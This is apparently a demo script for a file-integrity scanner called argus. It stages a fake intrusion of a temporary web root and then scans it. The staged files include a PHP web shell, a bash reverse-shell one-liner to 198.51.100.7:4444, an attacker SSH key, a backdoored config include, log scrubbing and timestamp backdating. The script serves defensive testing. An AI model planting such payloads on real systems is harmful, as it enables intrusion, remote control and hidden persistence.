"""Stage a fake compromise of a throwaway web root and watch argus triage it.

    python examples/attack_demo.py            # prints the scan, writes argus-demo-report.html

Everything happens in a temp directory with a temp key. Nothing outside it is touched,
and the "malicious" files are inert text that only *look* like attacker tooling.
"""

import os
import shutil
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from argus import cli  # noqa: E402


def write(root: Path, rel: str, text: str) -> Path:
    p = root / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")
    return p


def main() -> int:
    work = Path(tempfile.mkdtemp(prefix="argus-demo-"))
    os.environ["ARGUS_HOME"] = str(work / "keyring")
    root = work / "www"
    try:
        # --- a boring, healthy site -------------------------------------
        write(root, "index.php", "<?php require 'wp-config.php'; echo render_home();\n")
        write(root, "wp-config.php", "<?php define('DB_HOST', 'localhost');\n")
        write(root, "about.html", "<h1>About us</h1>\n")
        write(root, "uploads/invoice-2026.pdf", "%PDF-1.7 (pretend this is a PDF)\n")
        write(root, "logs/access.log", "203.0.113.9 - - GET / 200\n198.51.100.7 - - POST /wp-login.php 200\n")
        write(root, "logs/error.log", "[notice] server started\n")
        write(root, ".ssh/authorized_keys", "ssh-ed25519 AAAAC3Nza... admin@laptop\n")

        print("$ argus init www")
        cli.main(["init", str(root), "--no-journal"])

        # --- the intruder arrives ---------------------------------------
        # 1. a web shell dropped in uploads, disguised as an image
        write(root, "uploads/avatar.jpg.php", "<?php system($_GET['c']); ?>\n")
        # 2. config backdoored, then the old mtime restored to hide the edit
        cfg = root / "wp-config.php"
        st = cfg.stat()
        cfg.write_text("<?php define('DB_HOST', 'localhost'); @include '/tmp/.x';\n", encoding="utf-8")
        os.utime(cfg, ns=(st.st_atime_ns, st.st_mtime_ns))
        # 3. persistence: their own SSH key
        with open(root / ".ssh/authorized_keys", "a", encoding="utf-8") as fh:
            fh.write("ssh-ed25519 AAAAC3Nza... root@kali\n")
        # 4. a reverse shell left behind for later
        write(root, ".cache/.update.sh", "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n")
        # 5. covering tracks: their own line scrubbed out of the access log
        write(root, "logs/access.log", "203.0.113.9 - - GET / 200\n")
        # 6. an implant, backdated with `touch -d 2019-03-14` to look like it's always been there
        implant = write(root, "lib/libcache.so", "\x7fELF (inert stand-in for a dropped binary)\n")
        os.utime(implant, (1552521600, 1552521600))
        # 7. harmless changes, so you can see what *not* to panic about
        write(root, "about.html", "<h1>About us</h1><p>Now hiring!</p>\n")
        with open(root / "logs/error.log", "a", encoding="utf-8") as fh:
            fh.write("[notice] graceful restart\n")

        report = Path.cwd() / "argus-demo-report.html"
        print("\n$ argus scan www --report argus-demo-report.html")
        code = cli.main(["scan", str(root), "--no-journal", "--report", str(report)])
        print(f"\n(exit code {code})")
        return 0
    finally:
        shutil.rmtree(work, ignore_errors=True)


if __name__ == "__main__":
    sys.exit(main())
